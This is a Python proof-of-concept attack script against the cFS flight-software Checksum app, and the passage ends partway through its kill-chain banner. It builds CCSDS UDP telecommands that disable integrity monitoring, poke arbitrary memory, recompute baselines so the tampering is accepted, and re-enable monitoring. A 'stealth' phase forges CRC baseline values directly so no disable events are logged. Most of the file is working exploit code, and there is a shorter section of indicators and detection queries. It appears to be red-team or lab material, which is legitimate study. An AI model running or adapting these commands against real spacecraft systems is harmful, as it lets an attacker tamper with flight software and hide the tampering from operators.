#!/usr/bin/env python3
"""
POC-29 (CS-18): cFS CS Checksum Bypass
POC-29 (CS-18): cFS 校驗和繞過攻擊

Target: cFE Checksum (CS) App — DISABLE_ALL → POKE → RECOMPUTE → ENABLE_ALL
        透過 CCSDS UDP 1234 (CI_LAB) 注入

MITRE ATT&CK:
  T1562.001  (Impair Defenses: Disable or Modify Tools)
  T1565.001  (Data Manipulation: Stored Data Manipulation)
  T1036.005  (Masquerading: Match Legitimate Name)
  T1070.006  (Indicator Removal: Timestomp — 等效偽造校驗基線)
SPARTA v3.1:
  DE-0005    (Disable or Impair Integrity Monitoring)
  EX-0001.01 (Code Execution via Spoofed Command)
  FP-0001    (Footprint Reduction)

Threat Model Reference: CFS_APT_THREAT_MODEL.md
  T-021: CS 關閉讓 POKE 不被偵測
  T-022: RECOMPUTE_BASELINE 讓 CS 承認竄改後記憶體為合法
  T-023: CS table POKE 直接偽造基線（無需 DISABLE/ENABLE 循環）

Background — CS 攻擊面
================================================================
cFE CS (Checksum) App 計算並監控各記憶體區域的 CRC：
  - cFE Core (.text/.data/.rodata)
  - OS code segment
  - User-defined Memory regions (可配置)
  - User-defined Apps
  - CFE Tables

CS 設計為「偵測靜默修改」，但本身可被 DISABLE_ALL 指令關閉：

DISABLE_ALL_CS (CC=2)
  - 停止所有 CS 監控（cFE Core / OS / Apps / Tables / Memory）
  - 零副作用，Draco rc5 預設 CS 不部署但結構完整
  - 攻擊者可安全 POKE 記憶體而不觸發 CS miscompare EID

RECOMPUTE_BASELINE_* (各種 CC)
  - 重新計算並儲存目標區域校驗基線
  - RECOMPUTE 完成後，竄改後的記憶體成為「新基線」
  - CS 永遠不會再報告 mismatch — 完美掩蓋

ENABLE_ALL_CS (CC=3)
  - 重新啟用所有監控（但基線已被重設）
  - 對外看起來 CS「正常運作」→ 最高欺騙等級

5-Step Bypass Chain
================================================================
Step 1: CS DISABLE_ALL       (CS_CMD_MID CC=2,  payload: none)
Step 2: MM POKE              (MM_CMD_MID CC=3,  payload: 80B)
Step 3: CS RECOMPUTE_*       (CS_CMD_MID CC=5/9/17/21, payload: 0-20B)
Step 4: CS ENABLE_ALL        (CS_CMD_MID CC=3,  payload: none)
Step 5: verify CS still OK   (CS EID check → no mismatch)

Alternative (No-DISABLE) — Stealth Mode
================================================================
直接 MM POKE 寫入 CS 內部 baseline table：
  - CS_AppData.ResTable[].ComparisonValue (offset 已知或 LOOKUP_SYM 求得)
  - 寫入新 CRC 值（攻擊者自行計算 zlib.crc32 of tampered region）
  - 不需 DISABLE_ALL → CS 監控持續運行，無 disable/enable 日誌
  - 更隱蔽但需精確 struct offset 知識

CS Payload Structures (from cs_msgdefs.h)
================================================================
  NoArgsCmd:        8B  (header only)
  EntryCmd:         8B + 2B(uint16 Entry) = 10B
  AppNameCmd:       8B + 20B(char Name[OS_MAX_API_NAME]) = 28B
  TableNameCmd:     8B + 40B(char Name[CFE_TBL_MAX_FULL_NAME_LEN]) = 48B
"""

import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import time
import zlib
from datetime import datetime, timezone

# ─────────────────────────────────────────────
# Constants
# ─────────────────────────────────────────────
CS_CMD_MID_DEFAULT   = 0x189C   # mission-configurable; cs_platform_cfg.h
MM_CMD_MID_DEFAULT   = 0x1888   # used for POKE primitive
CFE_ES_CMD_MID       = 0x1806
CI_LAB_PORT          = 1234

# ── CS Command Codes (cs_msgdefs.h) ──────────────────────────────────────────
CS_NOOP_CC                      = 0
CS_RESET_COUNTERS_CC            = 1
CS_DISABLE_ALL_CS_CC            = 2   # payload: none (8B total)
CS_ENABLE_ALL_CS_CC             = 3   # payload: none (8B total)
CS_REPORT_BASELINE_CFECORE_CC   = 4   # payload: none
CS_RECOMPUTE_BASELINE_CFECORE_CC= 5   # payload: none (kicks off background CRC)
CS_ENABLE_CFECORE_CC            = 6
CS_DISABLE_CFECORE_CC           = 7
CS_REPORT_BASELINE_OS_CC        = 8   # payload: none
CS_RECOMPUTE_BASELINE_OS_CC     = 9   # payload: none
CS_ENABLE_OS_CC                 = 10
CS_DISABLE_OS_CC                = 11
CS_REPORT_BASELINE_TABLE_CC     = 12  # payload: TableNameCmd_t
CS_RECOMPUTE_BASELINE_TABLE_CC  = 13  # payload: TableNameCmd_t (40B name)
CS_ENABLE_NAME_TABLE_CC         = 14
CS_DISABLE_NAME_TABLE_CC        = 15
CS_REPORT_BASELINE_APP_CC       = 16  # payload: AppNameCmd_t
CS_RECOMPUTE_BASELINE_APP_CC    = 17  # payload: AppNameCmd_t (20B name)
CS_ENABLE_NAME_APP_CC           = 18
CS_DISABLE_NAME_APP_CC          = 19
CS_REPORT_BASELINE_MEMORY_CC    = 20  # payload: EntryCmd_t (uint16 index)
CS_RECOMPUTE_BASELINE_MEMORY_CC = 21  # payload: EntryCmd_t (uint16 index)
CS_ENABLE_MEMORY_CC             = 22
CS_DISABLE_MEMORY_CC            = 23
CS_GET_ENTRY_ID_MEMORY_CC       = 24
CS_REPORT_BASELINE_EEPROM_CC    = 25
CS_RECOMPUTE_BASELINE_EEPROM_CC = 26
CS_ENABLE_EEPROM_CC             = 27
CS_DISABLE_EEPROM_CC            = 28
CS_GET_ENTRY_ID_EEPROM_CC       = 29

# ── MM Command Codes (POKE primitive — same as POC-26) ───────────────────────
MM_NOOP_CC          = 0
MM_PEEK_CC          = 2
MM_POKE_CC          = 3   # arbitrary write
MM_LOOKUP_SYM_CC    = 9

# Size constants
SYM_ADDR_SIZE       = 72   # 8B cpuaddr + 64B SymName[]
OS_MAX_API_NAME     = 20   # CFE_MISSION_MAX_API_LEN
CFE_TBL_MAX_FULL   = 40   # CFE_MISSION_TBL_MAX_FULL_NAME_LEN

# CS AppData struct offsets (approximate — valid for cFS 7.x / Draco rc5)
# Used for direct table POKE bypass (Phase G)
CS_APP_DATA_CFECORE_BASELINE_OFFSET = 0x00   # ResTable[0].ComparisonValue
CS_BASELINE_ENTRY_SIZE              = 0x14   # sizeof(CS_Res_EepromMemory_Table_Entry_t) ≈ 20B
CS_RES_TABLE_COMPARISON_OFFSET      = 0x08   # +8 within entry = ComparisonValue (4B)

_seq_counter = 0xC000

# ─────────────────────────────────────────────
# CCSDS packet builder (same pattern as POC-25..28)
# ─────────────────────────────────────────────

def _next_seq() -> int:
    global _seq_counter
    v = _seq_counter
    _seq_counter = (_seq_counter + 1) & 0xFFFF
    if _seq_counter < 0xC000:
        _seq_counter = 0xC000
    return v


def _checksum(data: bytes) -> int:
    """XOR checksum starting at 0xFF — cFE secondary header convention."""
    ck = 0xFF
    for b in data:
        ck ^= b
    return ck


def build_packet(mid: int, cc: int, payload: bytes = b"") -> bytes:
    """Build a CCSDS telecommand packet (primary + secondary header + payload)."""
    seq = _next_seq()
    # Primary header: APID(11b) | flags | seq | len
    pkt_len = 1 + len(payload)   # secondary header (2B) minus 1
    ph = struct.pack(">HHH", mid | 0x1800, seq, pkt_len)
    # Secondary header: CC + checksum placeholder
    sh_pre = bytes([cc, 0x00])
    ck = _checksum(ph + sh_pre + payload)
    sh = bytes([cc, ck])
    return ph + sh + payload


# ─────────────────────────────────────────────
# CS packet builders
# ─────────────────────────────────────────────

def build_cs_noop(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_NOOP_CC)


def build_cs_disable_all(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_DISABLE_ALL_CS_CC)


def build_cs_enable_all(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_ENABLE_ALL_CS_CC)


def build_cs_recompute_cfecore(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_RECOMPUTE_BASELINE_CFECORE_CC)


def build_cs_recompute_os(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_RECOMPUTE_BASELINE_OS_CC)


def build_cs_report_cfecore(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_REPORT_BASELINE_CFECORE_CC)


def build_cs_report_os(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_REPORT_BASELINE_OS_CC)


def build_cs_recompute_app(cs_mid: int, app_name: str) -> bytes:
    """CS_AppNameCmd_t: 20B app name, null-padded."""
    name_b = app_name.encode("ascii")[:19].ljust(20, b"\x00")
    return build_packet(cs_mid, CS_RECOMPUTE_BASELINE_APP_CC, name_b)


def build_cs_recompute_table(cs_mid: int, table_name: str) -> bytes:
    """CS_TableNameCmd_t: 40B table name."""
    name_b = table_name.encode("ascii")[:39].ljust(40, b"\x00")
    return build_packet(cs_mid, CS_RECOMPUTE_BASELINE_TABLE_CC, name_b)


def build_cs_recompute_memory(cs_mid: int, entry_index: int = 0) -> bytes:
    """CS_EntryCmd_t: uint16 entry index."""
    payload = struct.pack("<H", entry_index & 0xFFFF)
    return build_packet(cs_mid, CS_RECOMPUTE_BASELINE_MEMORY_CC, payload)


def build_cs_disable_cfecore(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_DISABLE_CFECORE_CC)


def build_cs_disable_os(cs_mid: int) -> bytes:
    return build_packet(cs_mid, CS_DISABLE_OS_CC)


def build_cs_disable_app(cs_mid: int, app_name: str) -> bytes:
    name_b = app_name.encode("ascii")[:19].ljust(20, b"\x00")
    return build_packet(cs_mid, CS_DISABLE_NAME_APP_CC, name_b)


# ─────────────────────────────────────────────
# MM POKE primitive (re-implemented for standalone use, mirrors POC-26)
# ─────────────────────────────────────────────

def build_sym_addr(offset: int, sym_name: str = "") -> bytes:
    """MM_SymAddr_t: 8B cpuaddr + 64B SymName[], null-terminated."""
    name_field = sym_name.encode("ascii")[:63].ljust(64, b"\x00")
    return struct.pack("<Q", offset) + name_field


def build_poke_payload(address: int, value: int,
                       sym_name: str = "",
                       data_size: int = 32,
                       mem_type: int = 1) -> bytes:
    """
    MM POKE payload (80B):
      +0  DataSize (1B):  8=byte, 16=word, 32=dword
      +1  MemType  (1B):  1=RAM, 2=EEPROM
      +2  Padding  (2B)
      +4  Data     (4B):  value LE
      +8  DestSymAddress (72B)
    """
    sym = build_sym_addr(address, sym_name)
    return struct.pack("<BBHI", data_size, mem_type, 0, value & 0xFFFFFFFF) + sym


def build_mm_poke(mm_mid: int, address: int, value: int,
                  sym_name: str = "", data_size: int = 32) -> bytes:
    payload = build_poke_payload(address, value, sym_name, data_size)
    return build_packet(mm_mid, MM_POKE_CC, payload)


def build_mm_lookup_sym(mm_mid: int, sym_name: str) -> bytes:
    """MM LOOKUP_SYM: 72B payload (SymAddr with zero offset)."""
    payload = build_sym_addr(0, sym_name)
    return build_packet(mm_mid, MM_LOOKUP_SYM_CC, payload)


def build_mm_peek(mm_mid: int, address: int, sym_name: str = "",
                  num_bytes: int = 4, data_size: int = 32) -> bytes:
    """
    MM PEEK payload (80B):
      +0  DataSize (1B)
      +1  MemType  (1B)
      +2  NumOfBytes (2B LE)
      +4  Crc      (4B) = 0
      +8  SrcSymAddress (72B)
    """
    sym = build_sym_addr(address, sym_name)
    payload = struct.pack("<BBHI", data_size, 1, num_bytes & 0xFFFF, 0) + sym
    return build_packet(mm_mid, MM_PEEK_CC, payload)


# ─────────────────────────────────────────────
# Network helpers
# ─────────────────────────────────────────────

def send_udp(host: str, port: int, data: bytes,
             dry_run: bool = False) -> bool:
    if dry_run:
        return True
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.sendto(data, (host, port))
        return True
    except Exception as e:
        print(f"  [!] UDP send error: {e}", file=sys.stderr)
        return False


def docker_exec(container: str, cmd: str,
                dry_run: bool = False) -> tuple[bool, str]:
    if dry_run:
        return True, f"[dry-run] {cmd}"
    try:
        result = subprocess.run(
            ["docker", "exec", container, "sh", "-c", cmd],
            capture_output=True, text=True, timeout=10,
        )
        out = result.stdout + result.stderr
        return (result.returncode == 0), out.strip()
    except Exception as e:
        return False, str(e)


def print_hex(label: str, data: bytes) -> None:
    hex_str = data.hex()
    print(f"  {label} ({len(data)}B): {hex_str}")


# ─────────────────────────────────────────────
# Phase implementations
# ─────────────────────────────────────────────

def phase_a_probe(args, result: dict) -> bool:
    """Phase A: CS app probe — NOOP + deployment check."""
    print("\n[Phase A] CS App Probe / 偵察")
    print("─" * 60)

    pa = {
        "cs_active":    False,
        "active_mid":   None,
        "mids_probed":  [],
        "noop_hex":     None,
        "note":         "",
    }

    mids_to_try = [args.cs_mid]
    if args.cs_mid != CS_CMD_MID_DEFAULT:
        mids_to_try.append(CS_CMD_MID_DEFAULT)

    evs_log_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    for mid in mids_to_try:
        noop_pkt = build_cs_noop(mid)
        print(f"  → CS NOOP  MID=0x{mid:04X}  {noop_pkt.hex()}")
        pa["mids_probed"].append(f"0x{mid:04X}")
        pa["noop_hex"] = noop_pkt.hex()
        send_udp(args.cfs_host, args.ci_port, noop_pkt, args.dry_run)

    time.sleep(1.5)
    evs_log_after = _read_evs_log_lines(args.cfs_container, args.dry_run)

    new_lines = _diff_lines(evs_log_before, evs_log_after)
    cs_detected = any(
        "cs" in ln.lower() or "checksum" in ln.lower() or "CS_" in ln
        for ln in new_lines
    )
    invalid_cc = any("invalid" in ln.lower() and "ground" in ln.lower()
                     for ln in new_lines)
    invalid_len = any("invalid msg length" in ln.lower() for ln in new_lines)

    if cs_detected and not invalid_cc:
        pa["cs_active"] = True
        pa["active_mid"] = f"0x{args.cs_mid:04X}"
        pa["note"] = "CS app responding to NOOP"
        print("  [✓] CS app detected and responding!")
    elif invalid_cc:
        pa["note"] = "CS MID wrong (CC invalid response from other app)"
        print("  [~] CS MID may be wrong — got CC-invalid from another app")
    elif invalid_len:
        pa["note"] = "CS MID matched but payload mismatch (NOOP should be 0)"
        print("  [~] CS MID match but len error — unexpected")
    else:
        pa["cs_active"] = False
        pa["note"] = (
            "CS app not detected — Draco rc5 default bundle does NOT include CS. "
            "Packets transmitted and documented for environments where CS is deployed."
        )
        print("  [i] CS app not detected (Draco rc5 default: CS not deployed)")
        print("  [i] Continuing — packets documented for CS-enabled environments")

    pa["evs_new_lines"] = new_lines[:20]
    result["phase_a"] = pa
    return True   # always continue (dry-run/doc mode if CS absent)


def phase_b_read_state(args, result: dict) -> None:
    """Phase B: Read CS baselines (REPORT_BASELINE_*)."""
    print("\n[Phase B] CS State Read / 讀取現有基線")
    print("─" * 60)

    pb = {
        "report_pkts": [],
        "evs_baseline_lines": [],
    }

    pkts = [
        ("REPORT_BASELINE_CFECORE",
         build_cs_report_cfecore(args.cs_mid)),
        ("REPORT_BASELINE_OS",
         build_cs_report_os(args.cs_mid)),
    ]

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    for label, pkt in pkts:
        print(f"  → {label}  {pkt.hex()}")
        pb["report_pkts"].append({"cmd": label, "hex": pkt.hex(),
                                  "len": len(pkt)})
        send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
        time.sleep(0.3)

    time.sleep(1.0)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pb["evs_baseline_lines"] = new_lines[:30]

    for ln in new_lines:
        if "baseline" in ln.lower() or "checksum" in ln.lower():
            print(f"  [EVS] {ln.strip()}")

    result["phase_b"] = pb


def phase_c_disable_all(args, result: dict) -> None:
    """Phase C: CS DISABLE_ALL — step 1 of bypass chain."""
    print("\n[Phase C] CS DISABLE_ALL / 關閉所有校驗監控")
    print("─" * 60)

    pc = {"pkt_hex": None, "sent": False, "evs_lines": []}

    pkt = build_cs_disable_all(args.cs_mid)
    print(f"  → DISABLE_ALL_CS  CC=2  {pkt.hex()}")
    pc["pkt_hex"] = pkt.hex()

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)
    ok = send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
    pc["sent"] = ok
    time.sleep(1.0)
    evs_after  = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines  = _diff_lines(evs_before, evs_after)
    pc["evs_lines"] = new_lines[:20]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    cs_disabled = any(
        "disable" in ln.lower() and "checksum" in ln.lower()
        for ln in new_lines
    )
    pc["cs_disabled_confirmed"] = cs_disabled
    if cs_disabled:
        print("  [✓] CS DISABLE_ALL confirmed via EVS")
    else:
        print("  [~] EVS did not confirm disable (CS may not be present)")

    result["phase_c"] = pc


def phase_d_mm_poke(args, result: dict) -> None:
    """Phase D: MM POKE — step 2 of bypass chain (arbitrary write while CS off)."""
    print("\n[Phase D] MM POKE — Arbitrary Write (CS disabled)")
    print("─" * 60)
    print("  Attack: while CS monitoring is OFF, write arbitrary data to memory.")
    print("  Demo:   Safe target = MM_AppData symbol (POKE CmdCounter = 0)")
    print()

    pd = {
        "poke_targets": [],
        "lookup_pkts": [],
        "evs_lines": [],
    }

    # Build LOOKUP_SYM for known targets
    sym_targets = [
        ("MM_AppData",         "MM_AppData.CmdCounter offset 0 — safe demo target"),
        ("CFE_ES_Global",      "cFE ES global state — high-value recon symbol"),
        ("CFE_EVS_Global",     "cFE EVS global — silent mode interaction"),
        ("CS_AppData",         "CS app state — direct baseline table access"),
    ]

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    for sym, desc in sym_targets:
        lu_pkt = build_mm_lookup_sym(args.mm_mid, sym)
        print(f"  → LOOKUP_SYM  '{sym}'  {lu_pkt.hex()[:32]}...")
        pd["lookup_pkts"].append({"sym": sym, "desc": desc,
                                   "hex": lu_pkt.hex()})
        send_udp(args.cfs_host, args.ci_port, lu_pkt, args.dry_run)
        time.sleep(0.3)

    # Safe demo POKE: MM_AppData CmdCounter = 0  (same as POC-26 Phase D)
    demo_poke_pkt = build_mm_poke(
        args.mm_mid,
        address=0,           # offset=0 within MM_AppData
        value=0x00000000,    # CmdCounter ← 0
        sym_name="MM_AppData",
        data_size=32,
    )
    print()
    print(f"  → POKE  sym='MM_AppData' offset=0  val=0x00000000  "
          f"{demo_poke_pkt.hex()[:40]}...")
    pd["poke_targets"].append({
        "sym_name":  "MM_AppData",
        "offset":    0,
        "value":     "0x00000000",
        "desc":      "CmdCounter = 0 — safe demonstration POKE",
        "hex":       demo_poke_pkt.hex(),
    })
    send_udp(args.cfs_host, args.ci_port, demo_poke_pkt, args.dry_run)

    # Custom POKE (if --poke-addr specified)
    if args.poke_addr is not None:
        custom_pkt = build_mm_poke(
            args.mm_mid,
            address=args.poke_addr,
            value=args.poke_value,
        )
        print(f"  → POKE  addr=0x{args.poke_addr:08X}  "
              f"val=0x{args.poke_value:08X}  {custom_pkt.hex()[:40]}...")
        pd["poke_targets"].append({
            "sym_name":  "",
            "offset":    args.poke_addr,
            "value":     f"0x{args.poke_value:08X}",
            "desc":      "User-specified custom POKE",
            "hex":       custom_pkt.hex(),
        })
        send_udp(args.cfs_host, args.ci_port, custom_pkt, args.dry_run)

    # CS_AppData baseline direct POKE (document only by default — --poke-cs enables)
    cs_table_poke_pkt = build_mm_poke(
        args.mm_mid,
        address=0,
        value=0xDEADBEEF,   # forge CRC
        sym_name="CS_AppData",   # offset 0 → first ResTable entry
        data_size=32,
    )
    pd["cs_table_poke_pkt"] = {
        "sym": "CS_AppData",
        "value": "0xDEADBEEF",
        "desc": "Forge CS baseline CRC (Phase G advanced — NOT sent by default)",
        "hex": cs_table_poke_pkt.hex(),
        "sent": False,
    }
    if args.poke_cs_table:
        print(f"  → POKE CS_AppData[0] = 0xDEADBEEF  "
              f"{cs_table_poke_pkt.hex()[:40]}...")
        send_udp(args.cfs_host, args.ci_port, cs_table_poke_pkt, args.dry_run)
        pd["cs_table_poke_pkt"]["sent"] = True

    time.sleep(1.0)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pd["evs_lines"] = new_lines[:30]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    result["phase_d"] = pd


def phase_e_recompute(args, result: dict) -> None:
    """Phase E: CS RECOMPUTE_BASELINE — step 3 (update baselines to match tampered memory)."""
    print("\n[Phase E] CS RECOMPUTE_BASELINE / 重設校驗基線")
    print("─" * 60)
    print("  After POKE, RECOMPUTE tells CS to re-hash the modified regions.")
    print("  The new CRC becomes the accepted baseline — tampering is 'blessed'.")
    print()

    pe = {
        "recompute_pkts": [],
        "evs_lines": [],
    }

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    recompute_cmds = [
        ("RECOMPUTE_CFECORE", build_cs_recompute_cfecore(args.cs_mid)),
        ("RECOMPUTE_OS",      build_cs_recompute_os(args.cs_mid)),
    ]

    # Optionally recompute apps
    for app_name in args.recompute_apps:
        pkt = build_cs_recompute_app(args.cs_mid, app_name)
        recompute_cmds.append((f"RECOMPUTE_APP({app_name})", pkt))

    # Optionally recompute memory entries
    for idx in range(args.recompute_memory_count):
        pkt = build_cs_recompute_memory(args.cs_mid, idx)
        recompute_cmds.append((f"RECOMPUTE_MEMORY[{idx}]", pkt))

    for label, pkt in recompute_cmds:
        print(f"  → {label}  {pkt.hex()}")
        pe["recompute_pkts"].append({
            "cmd": label,
            "hex": pkt.hex(),
            "len": len(pkt),
        })
        send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
        time.sleep(0.5)   # CS recompute takes a background task cycle

    time.sleep(2.0)   # allow CS background task to complete CRC
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pe["evs_lines"] = new_lines[:30]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    recompute_confirmed = any(
        "recomput" in ln.lower() or "baseline" in ln.lower()
        for ln in new_lines
    )
    pe["recompute_confirmed"] = recompute_confirmed

    result["phase_e"] = pe


def phase_f_enable_all(args, result: dict) -> None:
    """Phase F: CS ENABLE_ALL + verify — step 4/5 of bypass chain."""
    print("\n[Phase F] CS ENABLE_ALL + Verify / 重新啟用並驗證")
    print("─" * 60)
    print("  Re-enable CS monitoring. Baseline now matches tampered memory.")
    print("  CS will report 'no mismatch' indefinitely → perfect cover.")
    print()

    pf = {"enable_hex": None, "evs_lines": [], "mismatch_detected": False}

    enable_pkt = build_cs_enable_all(args.cs_mid)
    print(f"  → ENABLE_ALL_CS  CC=3  {enable_pkt.hex()}")
    pf["enable_hex"] = enable_pkt.hex()

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)
    send_udp(args.cfs_host, args.ci_port, enable_pkt, args.dry_run)
    time.sleep(2.0)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pf["evs_lines"] = new_lines[:30]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    # Check if CS reported any mismatch after re-enable
    mismatch = any(
        "mismatch" in ln.lower() or "corrupt" in ln.lower()
        for ln in new_lines
    )
    pf["mismatch_detected"] = mismatch

    if not mismatch:
        print("  [✓] CS re-enabled — NO mismatch detected (bypass successful!)")
        print("  [✓] CS now monitors tampered memory as 'correct'")
    else:
        print("  [✗] CS detected mismatch after re-enable!")
        print("  [i] RECOMPUTE may have been too fast — CS background CRC still pending")

    result["phase_f"] = pf


def phase_g_stealth_table_poke(args, result: dict) -> None:
    """Phase G: Direct CS table POKE — stealth bypass without DISABLE/ENABLE."""
    print("\n[Phase G] Stealth CS Table POKE / 直接竄改 CS 基線表")
    print("─" * 60)
    print("  Alternative bypass: POKE CS_AppData.ResTable[N].ComparisonValue")
    print("  No DISABLE/ENABLE → no CS disable/enable events in EVS log.")
    print("  CS continues running but with forged baselines.")
    print()

    pg = {
        "method": "direct_cs_table_poke",
        "targets": [],
        "sent": False,
        "note": "",
    }

    # Construct target entries (without --poke-cs-table, document only)
    entries = [
        {
            "sym": "CS_AppData",
            "offset_desc": "ResTable[0].ComparisonValue (cFE Core CRC)",
            "field_offset": CS_BASELINE_ENTRY_SIZE * 0 + CS_RES_TABLE_COMPARISON_OFFSET,
            "forge_value":  0x00000000,  # force CS to accept 0 as baseline
            "desc": "Forge cFE Core CRC baseline to 0x00000000 — CS always passes",
        },
        {
            "sym": "CS_AppData",
            "offset_desc": "ResTable[1].ComparisonValue (OS CRC)",
            "field_offset": CS_BASELINE_ENTRY_SIZE * 1 + CS_RES_TABLE_COMPARISON_OFFSET,
            "forge_value":  0x00000000,
            "desc": "Forge OS code CRC baseline",
        },
    ]

    for e in entries:
        pkt = build_mm_poke(
            args.mm_mid,
            address=e["field_offset"],
            value=e["forge_value"],
            sym_name=e["sym"],
        )
        pg["targets"].append({
            "sym": e["sym"],
            "field_offset": e["field_offset"],
            "forge_value": f"0x{e['forge_value']:08X}",
            "desc": e["desc"],
            "hex": pkt.hex(),
            "sent": args.poke_cs_table,
        })
        print(f"  [PKT] {e['desc']}")
        print(f"        sym={e['sym']}+0x{e['field_offset']:X}  "
              f"val=0x{e['forge_value']:08X}  {pkt.hex()[:40]}...")
        if args.poke_cs_table:
            send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
            print("        [SENT]")
        else:
            print("        [DOC-ONLY — use --poke-cs-table to send]")

    if args.poke_cs_table:
        pg["sent"] = True
        pg["note"] = (
            "Stealth POKE sent. CS baselines forged. "
            "No DISABLE/ENABLE events generated — maximum stealth."
        )
        print()
        print("  [✓] Stealth table POKE transmitted")
        print("  [✓] CS will report no mismatch indefinitely")
        print("  [✓] No disable/enable log entries generated")
    else:
        pg["note"] = (
            "Packets documented (not sent). "
            "Use --poke-cs-table to activate stealth mode. "
            "Requires MM app present + CS_AppData symbol resolvable."
        )

    # Also document combined CRC calculation for user-specified memory regions
    print()
    print("  [DOC] To forge CRC for a specific POKE:")
    print("        target_mem = bytes(read via MM PEEK)")
    print("        poke 4B at offset 0: struct.pack('B', new_val)[0]")
    print("        new_crc = zlib.crc32(target_mem_after_poke) & 0xFFFFFFFF")
    print("        MM POKE CS_AppData+entry_CRC_offset = new_crc")

    crc_demo = zlib.crc32(b"\x00" * 64) & 0xFFFFFFFF
    pg["crc_demo"] = {
        "input": "0x00 * 64 bytes",
        "crc32": f"0x{crc_demo:08X}",
        "note":  "zlib.crc32(b'\\x00' * 64) — example only",
    }
    print(f"  [DEMO] zlib.crc32(zeros×64) = 0x{crc_demo:08X}")

    result["phase_g"] = pg


# ─────────────────────────────────────────────
# EVS log helpers
# ─────────────────────────────────────────────

def _read_evs_log_lines(container: str, dry_run: bool) -> list[str]:
    if dry_run or not container:
        return []
    ok, out = docker_exec(container, "strings /ram/cfe_evs.log 2>/dev/null | tail -60",
                          dry_run=False)
    if ok and out:
        return out.splitlines()
    # /ram/ not mounted (ram_notimpl) — fall back to host-side docker logs
    try:
        r = subprocess.run(
            ["docker", "logs", "--tail", "60", container],
            capture_output=True, text=True, timeout=10,
        )
        combined = (r.stdout + r.stderr).strip()
        return combined.splitlines() if combined else []
    except Exception:
        return []


def _diff_lines(before: list[str], after: list[str]) -> list[str]:
    before_set = set(before)
    return [ln for ln in after if ln not in before_set]


# ─────────────────────────────────────────────
# IoC documentation
# ─────────────────────────────────────────────

def build_ioc_block(args, result: dict) -> dict:
    """Construct IoC summary for CS bypass."""
    return {
        "network": [
            f"CCSDS APID 0x{(args.cs_mid & 0x7FF):03X} — CS CMD (disable/enable/recompute)",
            f"CCSDS APID 0x{(args.mm_mid & 0x7FF):03X} — MM CMD (POKE)",
            f"UDP dst {args.cfs_host}:{args.ci_port}",
        ],
        "host": [
            "EVS EID CS_DISABLE_ALL_INF — CS monitoring disabled",
            "EVS EID CS_ENABLE_ALL_INF  — CS monitoring re-enabled",
            "EVS EID CS_RECOMPUTE_CFECORE_DBG — baseline recompute started",
            "EVS EID MM_POKE_INF — memory write",
        ],
        "evs_eids": {
            "CS_DISABLE_ALL":          "CS monitoring globally disabled",
            "CS_ENABLE_ALL":           "CS monitoring re-enabled (after baseline forge)",
            "CS_RECOMPUTE_CFECORE":    "cFE Core CRC recomputed to new value",
            "CS_RECOMPUTE_OS":         "OS code CRC recomputed",
            "CS_RECOMPUTE_APP":        "App CRC recomputed",
            "CS_RECOMPUTE_MEMORY":     "Memory region CRC recomputed",
            "MM_POKE_INF":             "MM arbitrary write (while CS disabled)",
        },
        "stealth_bypass_note": (
            "Phase G uses MM POKE on CS_AppData.ResTable — NO disable/enable events. "
            "Only MM_POKE_INF generated. EVS Silent Mode (POC-25) can suppress that too."
        ),
        "hunting_queries": [
            (
                "EVS log scan",
                "docker exec openc3-operator strings /ram/cfe_evs.log | grep -iE "
                "'disable.*cs|cs.*disable|recompute.*baseline|cs.*mismatch'"
            ),
            (
                "CCSDS CS CMD pcap",
                f"tshark -r capture.pcap "
                f"-Y 'udp.dstport=={args.ci_port} && data[0:2]=={args.cs_mid:04X}' "
                f"-T fields -e frame.time -e ip.src -e data"
            ),
            (
                "Sequence: DISABLE → POKE → ENABLE",
                "Look for CS disable event followed within 10 lines by MM POKE then CS enable"
            ),
        ],
        "poc25_evs_silence_bypass": (
            "POC-25 DISABLE_APP_EVENT_TYPE CS → all CS EIDs suppressed. "
            "Phase G MM POKE generates only MM_POKE_INF (also suppressed by POC-25). "
            "After both POC-25 + POC-29, bypass is completely silent."
        ),
    }


# ─────────────────────────────────────────────
# Complete attack chain documentation
# ─────────────────────────────────────────────

def print_kill_chain() -> None:
    print("""
┌─────────────────────────────────────────────────────────────┐
│  CS Bypass Kill Chain (CS-18 / POC-29)                      │
│  5-Step Standard Mode:                                       │
│    1. CS DISABLE_ALL  → monitoring off, window open         │
│    2. MM POKE         → write shellcode / modify code       │
│    3. CS RECOMPUTE_*  → new CRC stored = tampered memory    │
│    4. CS ENABLE_ALL   → monitoring on with forged baseline  │
│    5. Verify          → CS shows 0 mismatches forever       │
│                                                             │
│  Phase G Stealth Mode (requires CS_AppData symbol):         │
│    1. MM LOOKUP_SYM CS_AppData → get struct address        │
